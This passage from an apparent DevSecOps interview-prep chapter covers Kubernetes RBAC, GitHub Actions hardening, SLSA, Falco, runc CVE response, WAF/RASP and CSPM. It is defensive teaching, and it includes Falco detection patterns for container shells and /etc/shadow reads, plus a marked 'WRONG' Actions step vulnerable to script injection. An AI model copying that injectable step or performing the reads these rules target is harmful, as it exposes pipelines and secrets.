OPA/Gatekeeper policy (enforced admission control):
```yaml
# K8sDisallowPrivilegedContainers ConstraintTemplate
# If spec.containers[*].securityContext.privileged == true → DENY
```

Pod Security Standards: `restricted` or `baseline` profile in the namespace will reject privileged pods.

CI/CD policy: Trivy, Checkov, and conftest can detect `privileged: true` in Kubernetes manifests before they're applied. Add this as a hard-fail in your pipeline.

**Process response:**

Document why `--privileged` is dangerous in your runbook. Run a blameless postmortem: "Why did the developer reach for --privileged? Was there documentation about the right approach? Was the right approach harder to use?" If the secure approach is harder to use than the insecure one, you have a developer experience problem, not just a security problem. Fix the tooling/documentation so that the right choice is the easy choice.

Don't punish the developer. Educate them with a specific example of privileged container escape, give them the correct approach to solving their actual problem, and use this as an opportunity to improve your security guardrails so this can't happen in the future. The goal is prevention, not blame.

---

### 3. How would you design a secure Kubernetes RBAC model for a multi-tenant SaaS platform?

Multi-tenant Kubernetes means multiple customers' workloads running in the same cluster, with the requirement that customer A cannot access customer B's data, configurations, or resources. RBAC is only one piece of this — namespaces, network policies, and pod security all contribute.

**Architecture overview:**

Namespace per tenant: each customer gets dedicated namespaces (`customer-a-prod`, `customer-a-staging`). This is the primary isolation boundary. All resources for a customer exist within their namespaces.

**RBAC design principles:**

ServiceAccount per deployment: each workload (frontend, API, worker) gets a unique ServiceAccount. No shared service accounts. `automountServiceAccountToken: false` on all ServiceAccounts, with tokens only mounted explicitly where needed.

Minimal RBAC per ServiceAccount:
```yaml
# API service SA: only needs to read its own config and secrets
rules:
- apiGroups: [""]
  resources: ["configmaps"]
  resourceNames: ["api-config"]   # SPECIFIC resource, not all configmaps
  verbs: ["get"]
- apiGroups: [""]
  resources: ["secrets"]
  resourceNames: ["api-db-creds"] # SPECIFIC secret
  verbs: ["get"]
```

No wildcard verbs, no wildcard resources, no ClusterRole when Role suffices.

**Tenant isolation at network layer:**

NetworkPolicy with default deny in every tenant namespace, then explicit allow-only rules for each service-to-service communication path. Tenants cannot reach each other's pods (different namespaces, different network segments).

**Multi-tenant specific concerns:**

Prevent namespace escape: tenants should not be able to access cluster-scoped resources (ClusterRole, ClusterRoleBinding, PersistentVolume, Node). Audit regularly: `kubectl auth can-i list clusterroles --as=system:serviceaccount:customer-a:default`.

Secrets isolation: each tenant's secrets in their own namespace. External Secrets Operator mapping to customer-specific paths in Vault/Secrets Manager.

Node isolation for sensitive tenants: use NodeAffinity and Taints/Tolerations to ensure high-risk customer workloads run on dedicated nodes, not shared with other tenants.

**Audit and monitoring:**

Enable Kubernetes audit logging (apiserver audit policy) with log of all RBAC decisions (allow and deny). Regular RBAC audit: `rbac-audit` tool, `kubectl-who-can` plugin. Alert on: attempts to access other tenants' namespaces, escalation attempts (trying to create ClusterRoleBindings), unexpected requests to cluster-scoped APIs.

**Regular review:**

RBAC rotates with team changes. Quarterly RBAC review: unused service accounts should be deleted, unused role bindings cleaned up. As Kubernetes versions upgrade, PSP → PSS migration must be planned.

---

### 4. Walk me through securing a GitHub Actions pipeline end-to-end (secrets, permissions, supply chain).

A GitHub Actions pipeline is a high-value attack target: it has access to your source code, production credentials, container registry, and cloud infrastructure. Compromising a pipeline is equivalent to compromise of your entire deployment capability.

**Layer 1 — Minimal permissions:**

Every workflow needs `permissions:` at the top. Default `permissions: write-all` is too broad. Specify exactly what's needed:
```yaml
permissions:
  contents: read          # Read source code
  pull-requests: write    # Comment on PRs
  id-token: write         # OIDC authentication
  # NOT: packages: write  unless publishing packages
  # NOT: security-events: write  unless uploading SARIF
```

At org level: set default permissions to `read` only. Workflows must explicitly request additional permissions.

**Layer 2 — No long-lived credentials:**

Replace stored AWS_ACCESS_KEY_ID + AWS_SECRET_ACCESS_KEY with OIDC:
```yaml
- uses: aws-actions/configure-aws-credentials@v4
  with:
    role-to-assume: arn:aws:iam::ACCOUNT:role/GitHubActions-Prod
    aws-region: us-east-1
```
AWS IAM role trust policy restricts to specific repo, branch, and workflow name. Credentials expire after 1 hour. No stored long-lived credentials anywhere.

**Layer 3 — Pin all actions to SHA:**
```yaml
# WRONG (supply chain risk):
- uses: actions/checkout@v4  # v4 can be changed by maintainer

# RIGHT (pinned to exact commit):
- uses: actions/checkout@b4ffde65f46336ab88eb53be808477a3936bae11  # v4.1.1
```
Use `dependabot` to automatically suggest SHA updates when new versions are released.

**Layer 4 — Script injection protection:**

User-controlled data (PR title, branch name, commit message) must never be interpolated directly into `run:` steps:
```yaml
# WRONG - injection risk:
- run: echo "Branch: ${{ github.head_ref }}"

# RIGHT - safe assignment:
- run: echo "Branch: $BRANCH"
  env:
    BRANCH: ${{ github.head_ref }}
```

**Layer 5 — Environment protection rules:**

For production deployments, require manual approval from designated reviewers. This adds a human gate before code deploys to production, preventing automated compromise from reaching prod.

**Layer 6 — Secret scanning and signed provenance:**

Scan every PR for accidentally committed secrets. Generate and verify SLSA provenance for all artifacts. Sign container images with Sigstore/cosign. Verify signatures before deploying in production.

**Layer 7 — Audit and monitoring:**

Enable GitHub audit log streaming to your SIEM. Alert on: workflows added or modified, new secrets created, permissions changed, self-hosted runners added (high risk). Regularly review all third-party actions in use.

---

### 5. What is SLSA and why does it matter? What level would you target for a financial services company?

SLSA (Supply-chain Levels for Software Artifacts, pronounced "salsa") is a security framework developed by Google and hosted at OpenSSF. It provides a graduated, standardized set of requirements for verifying the integrity of software artifacts — specifically, proving that a binary or container image was produced from a specific source code commit by a specific build process, without tampering.

The core problem SLSA solves: traditional trust models verify "who signed this" but not "how was this built." SolarWinds' attackers abused the "who signed this" trust by compromising the build process — the binary was signed legitimately, but by code that had been tampered with. SLSA would detect this.

**SLSA Levels:**

Level 0: No provenance, no guarantees. Most software today.

Level 1: Build process is scripted/automated and produces a provenance document. Provenance may be self-signed. Establishes baseline — proves the build is reproducible and documented. Relatively easy to achieve with GitHub Actions + slsa-github-generator.

Level 2: Provenance generated by a hosted, trusted build platform and cryptographically signed by that platform. GitHub Actions, Google Cloud Build, and similar services can produce Level 2 provenance. Verifier can confirm: this binary was built by GitHub Actions from commit abc123 in repo org/repo. Requires: OIDC, Sigstore/cosign integration.

Level 3: Build platform is hardened — ephemeral environments (no leftover state between builds), isolation between builds, non-falsifiable provenance. GitHub Actions with dedicated runners and Sigstore can achieve this. The build environment cannot be tampered with by the code being built.

Level 4: Two-party review of all changes, hermetic builds (completely isolated from network, deterministic output). Reproducible bit-for-bit. Highest assurance, highest cost. Appropriate for security-critical software (operating systems, cryptography libraries, Kubernetes itself).

**For a financial services company:**

Target SLSA Level 2 for all production services, Level 3 for payment processing and authentication infrastructure, Level 1 as minimum for all internal tooling.

Rationale for financial services:
- Regulatory pressure (PCI-DSS v4.0 addresses software supply chain)
- High-value target (financial data is among the most valuable)
- Third-party risk (core banking vendors, payment processors — require they provide SLSA Level 2+ for their software)
- Customer trust: demonstrable supply chain integrity is increasingly a sales differentiator

Implementation path:
1. Month 1: Implement SLSA Level 1 for all services (automated builds, provenance documents)
2. Month 2-3: Upgrade to Level 2 using GitHub Actions + slsa-github-generator + Sigstore
3. Month 4-6: Verify provenance at deployment time (deployment gate: reject any artifact without valid SLSA provenance)
4. Year 2: Critical infrastructure (auth, payments) to SLSA Level 3 with hardened build environments

---

### 6. How does Falco detect runtime threats? What are its limitations?

Falco is a cloud-native runtime security tool that monitors system calls at the kernel level to detect anomalous behavior in containers and on hosts. Originally created by Sysdig, now a CNCF project.

**Technical mechanism:**

Falco uses two methods to hook into the Linux kernel's system call interface:
1. **eBPF (Extended Berkeley Packet Filter)**: a safe sandbox inside the Linux kernel, attaches probes to syscall entry/exit points without requiring a loadable kernel module. More modern, works without recompiling the kernel.
2. **Kernel Module**: traditional approach, loads a custom module into the kernel. More powerful but requires matching kernel headers and risker to maintain.

For every system call made by any process on the system, Falco evaluates it against a set of rules written in YAML. Each rule has a `condition` (Falco filter expression) and an `output` (what to log when triggered). If a syscall matches a rule condition, Falco sends an alert.

Example: Rule "Shell spawned in container" has condition: `spawned_process AND container.id != host AND proc.name in (bash, sh, zsh)`. Any container that runs a shell triggers this rule.

Falco has access to rich context per syscall: container name and image, pod name and namespace, user UID, parent process, file descriptor details, network connection details, Kubernetes metadata (from K8s API). This context makes rules precise and alerts actionable.

**What Falco detects well:**
- Shells spawned in containers (never legitimate in production stateless containers)
- Sensitive file reads (/etc/shadow, /proc/keys, cloud metadata endpoints)
- Network connections to unexpected destinations
- Privilege escalation attempts (setuid, capability changes)
- Cryptocurrency mining tool execution
- Data exfiltration patterns (large outbound data, unusual destinations)
- kubectl exec into production pods
- Container runtime manipulation attempts

**Limitations:**

Performance overhead: Falco intercepts every syscall. High-frequency syscall applications (databases, high-throughput APIs) can see 10-20% performance overhead with kernel module, less with eBPF.

Rule maintenance: Default rules generate false positives for your specific environment. Every exception to a rule must be explicitly configured. Initial setup requires 2-4 weeks of tuning.

Application-layer blindness: Falco sees syscalls, not HTTP requests. It can detect "this process made a network connection" but not "this request contained a SQL injection payload." For application-layer detection, pair with WAF or RASP.

Evasion: sophisticated attackers who know Falco's rules can evade detection by avoiding flagged syscalls or mimicking legitimate behavior patterns. Falco is not a foolproof detection system.

No prevention: Falco is detection-only. It alerts, it does not block. For blocking, pair with admission controllers (OPA/Gatekeeper) and network policies.

Kernel compatibility: eBPF mode requires kernel 4.14+. Some enterprise distributions run older kernels. Kernel module mode works on older kernels but adds operational complexity.

Despite limitations, Falco provides visibility into runtime behavior that no other Kubernetes-native tool provides. Properly tuned, it's a valuable component of a defense-in-depth strategy.

---

### 7. A container escape vulnerability (like CVE-2019-5736) was just disclosed. What's your incident response?

CVE-2019-5736 was a critical runc vulnerability (CVSS 8.6) allowing a malicious container to overwrite the runc binary, enabling host code execution when the next container was spawned. When a vulnerability of this class is disclosed, response must be fast because exploitation details are often published alongside the CVE.

**T+0 — Initial disclosure:**

Severity assessment: Who is affected? CVE-2019-5736 affected Docker, containerd, LXC — essentially every Linux container runtime. Our exposure: all Kubernetes nodes and all Docker hosts.

Immediate communication: security team to CISO, engineering leads. Draft initial stakeholder notification with: what is affected, severity, exploitation status, our current exposure assessment, and expected timeline to patch.

**T+1 hour — Scope assessment:**

Inventory all container runtime versions:
```bash
# On each node:
docker --version  # docker 18.09.0 (vulnerable if < 18.09.2)
containerd --version
runc --version    # runc 1.0.0-rc6 (fixed version)

# Kubernetes node check:
kubectl get nodes -o jsonpath='{.items[*].status.nodeInfo.containerRuntimeVersion}'
```

Identify exploit conditions: CVE-2019-5736 required the attacker to be root inside the container (UID 0). Our containers running as root? Check PodSecurityStandards enforcement. If all containers run as non-root: risk is significantly reduced (escalation required first).

**T+2 hours — Immediate risk reduction:**

Even before patching, reduce attack surface:
- Review any `kubectl exec` into pods (disable if possible)
- Review any pods with `privileged: true` (eliminate or isolate)
- Review pods running as root (use PSS to flag/deny)
- Enable gVisor (if available in your environment) for highest-risk workloads

**T+4-8 hours — Patch deployment:**

Patch runc first (it's the actual vulnerable component):
```bash
# Ubuntu/Debian:
apt-get update && apt-get upgrade -y runc containerd.io

# CentOS/RHEL:
yum update -y runc

# Verify fix:
runc --version  # Must be >= 1.0-rc6 for this CVE
```

For Kubernetes nodes: cordon (prevent new pod scheduling), drain (evict existing pods), patch, uncordon. Perform node-by-node to maintain availability.

**T+24 hours — Verification and documentation:**

Verify all nodes are patched. Run container security scanner to confirm. Document timeline, actions taken, and verification. For regulated industries: retain evidence of patch timeline for compliance auditors.

**Post-incident:**

Process question: "How quickly could we patch if this were a CVSS 10.0 with active exploitation?" If answer is "days," improve the patching pipeline. Kubernetes managed node groups (EKS managed node groups, GKE node auto-provisioning) can significantly accelerate node patching. Consider Bottlerocket (minimal, security-focused OS) for container hosts — it supports automatic updates and has smaller attack surface than general-purpose OS.

---

### 8. Compare WAF and RASP. When would you use each, and can they be used together?

WAF (Web Application Firewall) and RASP (Runtime Application Self-Protection) are both web application security controls, but they operate at fundamentally different layers and have complementary strengths.

**WAF: Network-level inspection**

A WAF sits between the internet and your applications (as a reverse proxy or inline device). It inspects HTTP request and response content, applying rules to detect known attack patterns. ModSecurity with the OWASP Core Rule Set (CRS) is the open-source standard. Commercial offerings include AWS WAF, Cloudflare WAF, Imperva.

WAF works by pattern matching: "does this HTTP request contain a known attack signature?" The OWASP CRS has hundreds of rules covering SQLi, XSS, RFI, path traversal, and more. WAF blocks or logs requests that match these patterns.

Strengths: No application modification needed. Protects all services behind it simultaneously. Fast deployment. Good at blocking high-volume automated attacks using known payloads.

Weakness: Pattern-based, bypassable with obfuscation. No application context (treats all requests the same). False positives on legitimate content containing "SQL-like" strings. Cannot detect business logic attacks or novel attack patterns.

**RASP: Application-level protection**

RASP embeds directly inside the application process, hooking into the application framework. It intercepts internal function calls at runtime — specifically, the moments when user-controlled data is about to reach a dangerous operation (SQL execute, OS command, file open).

Example: When your application calls `db.execute("SELECT ... " + userInput)`, RASP intercepts that call, inspects whether `userInput` is tainted (came from an HTTP request), and blocks the execution if it detects SQL injection in the tainted data. This is not pattern-matching — RASP understands the application's internal state.

Strengths: Context-aware (knows exactly what's happening inside the app). Harder to bypass (attacker must defeat application-level interception). Lower false positive rate. Detects novel attack patterns based on behavior, not signatures.

Weakness: Language-specific (different RASP for each runtime). Performance overhead (intercepting function calls). Instrumentation complexity (each application must be configured). Can interfere with application behavior.

**Used together — defense in depth:**

WAF handles the volume: 90% of attacks are automated scans with known payloads. WAF blocks these efficiently at the edge, before they reach application servers. This reduces load on both application servers and RASP.

RASP handles the sophistication: the 10% of attacks that bypass WAF (obfuscation, encoding tricks, novel patterns) are caught by RASP at the application layer. RASP provides true zero-day protection — it doesn't need to know about a specific attack pattern, just that user data is reaching a dangerous function.

When to use each:
- WAF only: limited budget, need broad coverage quickly, well-understood attack patterns
- WAF + RASP: high-value applications (payment processing, PII-heavy), sophisticated threat actors
- RASP only: application-specific deployment with existing network security controls

Most financial services and healthcare companies use both — WAF for perimeter protection and cost efficiency, RASP for applications handling regulated data.

---

### 9. How would you implement a Cloud Security Posture Management (CSPM) program from scratch?

CSPM continuously audits cloud configuration against security best practices and compliance standards. Starting from scratch means building both the technical capability and the process to act on findings.

**Phase 1 — Discovery and baseline (weeks 1-2):**

Inventory: what cloud accounts exist? Many organizations have "shadow cloud" — accounts created by teams without central oversight. Use AWS Organizations, GCP Resource Manager, or Azure Management Groups to discover all accounts. Don't assume you know all your cloud footprint.

Baseline scan: run Prowler (AWS), ScoutSuite (multi-cloud), or cloud-native tools (AWS Security Hub, GCP Security Command Center, Microsoft Defender for Cloud) against all accounts. Document current state without making changes yet.

Prioritize findings: you'll have hundreds or thousands of findings. Prioritize by: (1) critical misconfigs with immediate exploitation risk (open S3 buckets, open security groups on databases), (2) compliance violations with regulatory deadline, (3) IAM issues (wildcard permissions, no MFA on root).

**Phase 2 — Quick wins (weeks 3-4):**

Fix the obvious critical issues immediately:
- Enable S3 Block Public Access at account level (prevents any bucket going public)
- Enable MFA on root accounts
- Enable CloudTrail in all regions (logging)
- Enable AWS Config (continuous resource configuration tracking)
- Enable GuardDuty (threat detection)

These are often one-line configuration changes with massive security impact.

**Phase 3 — Continuous scanning infrastructure (month 2):**

Schedule CSPM scans:
```bash
# Prowler in GitHub Actions (runs nightly, results in Security Hub):
- name: Prowler CSPM Scan
  run: |
    prowler aws \
      --compliance cis_1.4_aws \
      --output-formats json-asff \
      --send-sh-only-fails  # Send to Security Hub only fails
  env:
    AWS_DEFAULT_REGION: us-east-1
    # IAM role with SecurityAudit policy
```

Integrate findings into tracking system: new findings → auto-create JIRA tickets, assigned to the team owning that account/service. Priority mapped to CVSS or CIS benchmark severity.

**Phase 4 — Policy as code (month 3+):**

Preventive controls using AWS Config Rules or custom Checkov/tfsec rules in IaC pipeline. Block non-compliant resources from being created in the first place, not just detect after creation.

```yaml
# GitHub Actions gate: fail PR if IaC introduces misconfiguration
- name: Checkov IaC scan
  run: |
    checkov -d ./terraform \
      --check CKV_AWS_18 \     # S3 access logging
      --check CKV_AWS_19 \     # S3 encryption
      --check CKV_AWS_23 \     # Security group no open SSH
      --output sarif > checkov.sarif
```

**Phase 5 — Metrics and governance:**

Track: total finding count over time (should trend down), mean time to remediate by severity, number of recurring findings (same misconfig that was "fixed" but recurred). Report to CISO monthly: security posture trend, compliance coverage percentage, top risk areas.

---

### 10. What are the most important security metrics in a DevSecOps program, and how do you report them to executives?

Security metrics serve two purposes: operational (help the security and engineering team make decisions) and executive (help leadership understand risk and justify investment).

**Operational metrics for engineering teams:**

Mean Time to Detect (MTTD): from when a vulnerability is introduced (commit) to when it's detected (scan, manual discovery). Measured in minutes for CI/CD-detected issues, days for manually discovered issues. Target: MTTD < 15 minutes for code-level vulnerabilities (CI/CD), < 4 hours for runtime vulnerabilities (SIEM).

Mean Time to Respond (MTTR): from detection to remediation deployed. Target by severity: Critical = 24h, High = 7 days, Medium = 30 days, Low = 90 days.

Escape Rate: percentage of vulnerabilities that reach production without being caught in the pipeline. Calculated as: (vulns found in prod / total vulns found) × 100. Target: < 5% for Critical, < 10% for High.

Pipeline Coverage: percentage of services with security scanning (SAST, SCA, container scan) configured and running in CI/CD. Target: 100%. Gaps in coverage represent blind spots.

False Positive Rate by tool: percentage of tool findings that are actually false positives. Track monthly per tool. Target: < 15% for SAST, < 10% for DAST. Rising FP rate signals need for tuning.

Vulnerability Age: average age of open vulnerabilities by severity. If Critical vulnerabilities are averaging 5 days to remediate when SLA is 24h, you have a process problem.

Security Debt: sum of (vulnerability count × severity weight) over time. A decreasing trend shows the program is working.

**Executive metrics and reporting:**

Executives don't make security decisions based on "we found 47 SQLi vulnerabilities." They make decisions based on business risk: financial exposure, regulatory consequences, operational impact, reputational risk.

Translation framework:
- Technical: "CVE-2023-44487 HTTP/2 Rapid Reset in 3 services"
- Business: "Denial-of-service vulnerability in our API gateway, payment processing, and user authentication services. If exploited, these services could be taken offline for hours. Revenue impact at our normal processing rate: $45K/hour in lost transactions. Additionally, SLA breaches trigger contractual penalties with enterprise customers. Fix cost: 6 engineering hours."

Executive dashboard (monthly):
1. Security posture trend: are we getting better or worse? (single chart showing vulnerability count trend + SLA compliance over 12 months)
2. Risk exposure: what is our current highest-risk exposure? (top 3 items in business terms)
3. Investment efficiency: what did security investment prevent? (estimated breach cost avoided based on fixed vulnerabilities × industry breach probability)
4. Compliance status: are we meeting regulatory requirements? (percentage of CIS/SOC 2/PCI controls in place)
5. Incidents and near-misses: what happened this month? (even near-misses are valuable data points)

Framing security investment as business risk reduction, not as a technical compliance exercise, is what drives executive buy-in and appropriate budget allocation. Every security metric should answer the question: "What would happen to our business if we didn't have this program?"

---

*End of Chapter 18: DevSecOps — Security as Code*

> **Series Summary**: Chapters 16-18 covered the complete Identity and Application Security domain: IAM fundamentals through OAuth2/JWT/SAML vulnerabilities, Secure SDLC from threat modeling through DAST and SCA, and DevSecOps from container security through Kubernetes hardening, CI/CD pipeline security, and runtime threat detection. These three chapters together address the core security concerns of modern cloud-native software development.
